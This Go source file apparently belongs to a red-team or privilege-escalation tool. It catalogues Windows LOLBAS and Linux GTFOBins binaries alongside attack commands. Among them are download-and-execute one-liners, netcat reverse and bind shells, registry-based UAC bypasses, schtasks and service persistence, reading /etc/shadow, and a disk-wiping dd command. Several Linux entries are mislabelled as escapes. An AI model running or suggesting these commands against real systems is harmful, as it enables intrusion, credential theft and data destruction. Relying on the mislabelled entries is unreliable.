package server

// windowsLOLBins maps Windows binaries to escape/download techniques.
// Sourced from LOLBAS project (https://github.com/LOLBAS-Project/LOLBAS).
// This is a curated subset of the ~200 LOLBins documented.

type LOLBinsEntry struct {
	Techniques []string // suid, sudo, command_execution, download, encode, etc.
	Commands   []string // Example commands
}

var windowsLOLBins = map[string]LOLBinsEntry{
	// Command execution
	"cmd.exe": {
		Techniques: []string{"command_execution"},
		Commands:   []string{"cmd.exe /c <command>", "cmd.exe /k <command>"},
	},
	"powershell.exe": {
		Techniques: []string{"command_execution", "download", "encoded_command"},
		Commands: []string{
			"powershell -c <command>",
			"powershell -enc <base64>",
			"powershell IEX(New-Object Net.WebClient).DownloadString('<url>')",
		},
	},
	// Download
	"certutil.exe": {
		Techniques: []string{"download", "encode"},
		Commands: []string{
			"certutil -urlcache -f <url> <output>",
			"certutil -encode <input> <output>",
			"certutil -decode <input> <output>",
		},
	},
	"bitsadmin.exe": {
		Techniques: []string{"download"},
		Commands: []string{
			"bitsadmin /transfer job /download /priority high <url> <output>",
		},
	},
	"mshta.exe": {
		Techniques: []string{"download", "command_execution"},
		Commands: []string{
			"mshta vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run \"\"<command>\"\":close\")",
			"mshta <url>.hta",
		},
	},
	"msiexec.exe": {
		Techniques: []string{"download", "install"},
		Commands: []string{
			"msiexec /q /i <url>",
			"msiexec /q /i <local.msi>",
		},
	},
	"rundll32.exe": {
		Techniques: []string{"command_execution", "download"},
		Commands: []string{
			"rundll32.exe javascript:\"\\..mshtml,RunHTMLApplication <script>",
			"rundll32.exe <url>,<entry>",
		},
	},
	"regsvr32.exe": {
		Techniques: []string{"download", "command_execution"},
		Commands: []string{
			"regsvr32 /s /n /u /i:<url> scrobj.dll",
		},
	},
	"wmic.exe": {
		Techniques: []string{"command_execution", "download"},
		Commands: []string{
			"wmic process call create <command>",
			"wmic os get /format:\"<url>\"",
		},
	},
	"cscript.exe": {
		Techniques: []string{"script_execution"},
		Commands: []string{
			"cscript <script.vbs>",
		},
	},
	"wscript.exe": {
		Techniques: []string{"script_execution"},
		Commands: []string{
			"wscript <script.vbs>",
			"wscript <url>.vbs",
		},
	},
	// File operations
	"esentutl.exe": {
		Techniques: []string{"copy", "download"},
		Commands: []string{
			"esentutl /y <src> /d <dst>",
		},
	},
	"extrac32.exe": {
		Techniques: []string{"extract"},
		Commands: []string{
			"extrac32 <url>.cab <output>",
		},
	},
	"findstr.exe": {
		Techniques: []string{"download"},
		Commands: []string{
			"findstr /v a <url> > <output>",
		},
	},
	"makecab.exe": {
		Techniques: []string{"compress"},
		Commands: []string{
			"makecab <src> <dst>",
		},
	},
	"replace.exe": {
		Techniques: []string{"copy"},
		Commands: []string{
			"replace <src> <dst> /A",
		},
	},
	// Registry
	"reg.exe": {
		Techniques: []string{"registry_read", "registry_write"},
		Commands: []string{
			"reg query <key>",
			"reg add <key> /v <value> /d <data>",
		},
	},
	"regedit.exe": {
		Techniques: []string{"registry_import"},
		Commands: []string{
			"regedit /s <file.reg>",
		},
	},
	// Scheduled tasks
	"schtasks.exe": {
		Techniques: []string{"schedule", "persistence"},
		Commands: []string{
			"schtasks /create /tn <name> /tr <command> /sc once /st 00:00",
			"schtasks /run /tn <name>",
		},
	},
	// Services
	"sc.exe": {
		Techniques: []string{"service_create", "persistence"},
		Commands: []string{
			"sc create <name> binPath= <command>",
			"sc start <name>",
		},
	},
	// Network
	"nc.exe": {
		Techniques: []string{"reverse_shell", "bind_shell"},
		Commands: []string{
			"nc -e cmd.exe <host> <port>",
			"nc -l -p <port> -e cmd.exe",
		},
	},
	"ncat.exe": {
		Techniques: []string{"reverse_shell", "bind_shell"},
		Commands: []string{
			"ncat <host> <port> -e cmd.exe",
			"ncat -l -p <port> -e cmd.exe",
		},
	},
	// DLL side-loading (rundll32 already defined above)
	"control.exe": {
		Techniques: []string{"dll_execution"},
		Commands: []string{
			"control <dll>",
		},
	},
	"mofcomp.exe": {
		Techniques: []string{"wmi_execution"},
		Commands: []string{
			"mofcomp <file.mof>",
		},
	},
	// Information gathering
	"whoami.exe": {
		Techniques: []string{"reconnaissance"},
		Commands: []string{
			"whoami /all",
			"whoami /priv",
		},
	},
	"net.exe": {
		Techniques: []string{"reconnaissance", "lateral_movement"},
		Commands: []string{
			"net user",
			"net localgroup administrators",
			"net use \\\\<host>\\<share>",
		},
	},
	"ipconfig.exe": {
		Techniques: []string{"reconnaissance"},
		Commands: []string{
			"ipconfig /all",
		},
	},
	"netstat.exe": {
		Techniques: []string{"reconnaissance"},
		Commands: []string{
			"netstat -ano",
		},
	},
	"tasklist.exe": {
		Techniques: []string{"reconnaissance"},
		Commands: []string{
			"tasklist /v",
		},
	},
	"systeminfo.exe": {
		Techniques: []string{"reconnaissance"},
		Commands: []string{
			"systeminfo",
		},
	},
	// UAC bypass techniques
	"fodhelper.exe": {
		Techniques: []string{"uac_bypass"},
		Commands: []string{
			"reg add HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command /ve /d <command> /f",
			"fodhelper",
		},
	},
	"eventvwr.exe": {
		Techniques: []string{"uac_bypass"},
		Commands: []string{
			"reg add HKCU\\Software\\Classes\\mscfile\\shell\\open\\command /ve /d <command> /f",
			"eventvwr",
		},
	},
	"sdclt.exe": {
		Techniques: []string{"uac_bypass"},
		Commands: []string{
			"reg add HKCU\\Software\\Classes\\Folder\\shell\\open\\command /ve /d <command> /f",
			"sdclt",
		},
	},
}

// linuxGTFOBins is the curated escape map (extended in Wave 1).
// This extends the existing 24 entries to 100+.
var linuxGTFOBinsExtended = map[string]string{
	// Original entries are in linuxprivescgtfo.go
	// Additional entries for Wave 1 expansion:
	"base64":       `echo <base64> | base64 -d | sh`,
	"busybox":      `busybox sh`,
	"cat":          `cat /etc/shadow`,
	"cpulimit":     `cpulimit -l 100 -f /bin/sh`,
	"crontab":      `crontab -e`,
	"curl":         `curl <url> | sh`,
	"dd":           `dd if=/dev/zero of=/dev/sda`,
	"docker":       `docker run -v /:/mnt -it ubuntu chroot /mnt sh`,
	"dpkg":         `dpkg -i <package>`,
	"easy_install": `easy_install <url>`,
	"emacs":        `emacs -Q -nw --eval '(shell "/bin/sh")'`,
	"env":          `env /bin/sh`,
	"expand":       `expand <file>`,
	"expect":       `expect -c 'spawn /bin/sh; interact'`,
	"facter":       `facter`,
	"file":         `file <file>`,
	"find":         `find . -exec /bin/sh \\;`,
	"flock":        `flock -u / /bin/sh`,
	"gawk":         `gawk 'BEGIN {system(\"/bin/sh\")}'`,
	"gcc":          `gcc -wrapper /bin/sh,-c .`,
	"gdb":          `gdb -nx -ex '!sh' -ex quit`,
	"git":          `git branch -m x x--command=/bin/sh`,
	"head":         `head -c1 /dev/zero > /dev/null`,
	"ionice":       `ionice /bin/sh`,
	"jq":           `jq -r 'keys[]' <file>`,
	"kubectl":      `kubectl exec -it <pod> -- /bin/sh`,
	"ld.so":        `/lib/ld-linux.so.2 /bin/sh`,
	"logsave":      `logsave /dev/null /bin/sh -i`,
	"lua":          `lua -e 'os.execute(\"/bin/sh\")'`,
	"make":         `make -s <target>`,
	"man":          `man man`,
	"more":         `more <file>`,
	"mount":        `mount -o bind /bin/sh /tmp/sh`,
	"mv":           `mv /bin/sh /tmp/sh`,
	"nano":         `nano -s /bin/sh`,
	"nc":           `nc -l -p <port> -e /bin/sh`,
	"netcat":       `netcat -l -p <port> -e /bin/sh`,
	"nice":         `nice /bin/sh`,
	"nmap":         `nmap --interactive`,
	"nohup":        `nohup /bin/sh`,
	"openvt":       `openvt -s /bin/sh`,
	"perl":         `perl -e 'exec \"/bin/sh\";'`,
	"php":          `php -r 'system(\"/bin/sh\");'`,
	"pic":          `pic -U /dev/null`,
	"puppet":       `puppet apply -e 'exec {\"/bin/sh\": path => \"/bin\"}'`,
	"python":       `python -c 'import os; os.system(\"/bin/sh\")'`,
	"python3":      `python3 -c 'import os; os.system(\"/bin/sh\")'`,
	"rake":         `rake`,
	"readelf":      `readelf -a /bin/sh`,
	"rlwrap":       `rlwrap /bin/sh`,
	"rpm":          `rpm -i <package>`,
	"rsync":        `rsync -e /bin/sh`,
	"ruby":         `ruby -e 'exec \"/bin/sh\"'`,
	"run-parts":    `run-parts --new-session --regex '. /bin/sh' /bin`,
	"screen":       `screen -D -m /bin/sh`,
	"script":       `script -c /bin/sh /dev/null`,
	"sed":          `sed -e '' -n -e '1e exec sh' /dev/null`,
	"service":      `service <name> start`,
	"setarch":      `setarch x86_64 /bin/sh`,
	"socat":        `socat stdin exec:/bin/sh`,
	"sort":         `sort <file>`,
	"ssh":          `ssh <user>@<host>`,
	"stdbuf":       `stdbuf -i0 /bin/sh`,
	"strace":       `strace -o /dev/null /bin/sh`,
	"strings":      `strings <file>`,
	"sudo":         `sudo -l`,
	"svn":          `svn log`,
	"tail":         `tail -f /dev/null`,
	"taskset":      `taskset 1 /bin/sh`,
	"tclsh":        `tclsh`,
	"tcpdump":      `tcpdump -nn -w - | sh`,
	"tee":          `tee <file>`,
	"telnet":       `telnet <host> <port>`,
	"time":         `time /bin/sh`,
	"timeout":      `timeout 1 /bin/sh`,
	"tmux":         `tmux new-session -d /bin/sh`,
	"tr":           `tr a-z A-Z`,
	"ul":           `ul`,
	"unshare":      `unshare /bin/sh`,
	"vi":           `vi -c ':!/bin/sh'`,
	"vim":          `vim -c ':!/bin/sh'`,
	"watch":        `watch /bin/sh`,
	"wget":         `wget <url> -O - | sh`,
	"whiptail":     `whiptail`,
	"whois":        `whois <domain>`,
	"xargs":        `xargs -a /dev/null /bin/sh`,
	"xxd":          `xxd <file>`,
	"yum":          `yum install <package>`,
	"zip":          `zip -T <file>`,
	"zsh":          `zsh`,
}

// GetLOLBinsEntry returns LOLBins entry for a binary.
// Platform: "windows" or "linux"
func GetLOLBinsEntry(binary, platform string) (LOLBinsEntry, bool) {
	switch platform {
	case "windows":
		entry, ok := windowsLOLBins[binary]
		return entry, ok
	case "linux":
		if cmd, ok := linuxGTFOBinsExtended[binary]; ok {
			return LOLBinsEntry{
				Techniques: []string{"suid", "sudo"},
				Commands:   []string{cmd},
			}, true
		}
		// Fall back to original GTFOBins
		if cmd, ok := linuxGTFOBins[binary]; ok {
			return LOLBinsEntry{
				Techniques: []string{"suid", "sudo"},
				Commands:   []string{cmd},
			}, true
		}
	}
	return LOLBinsEntry{}, false
}
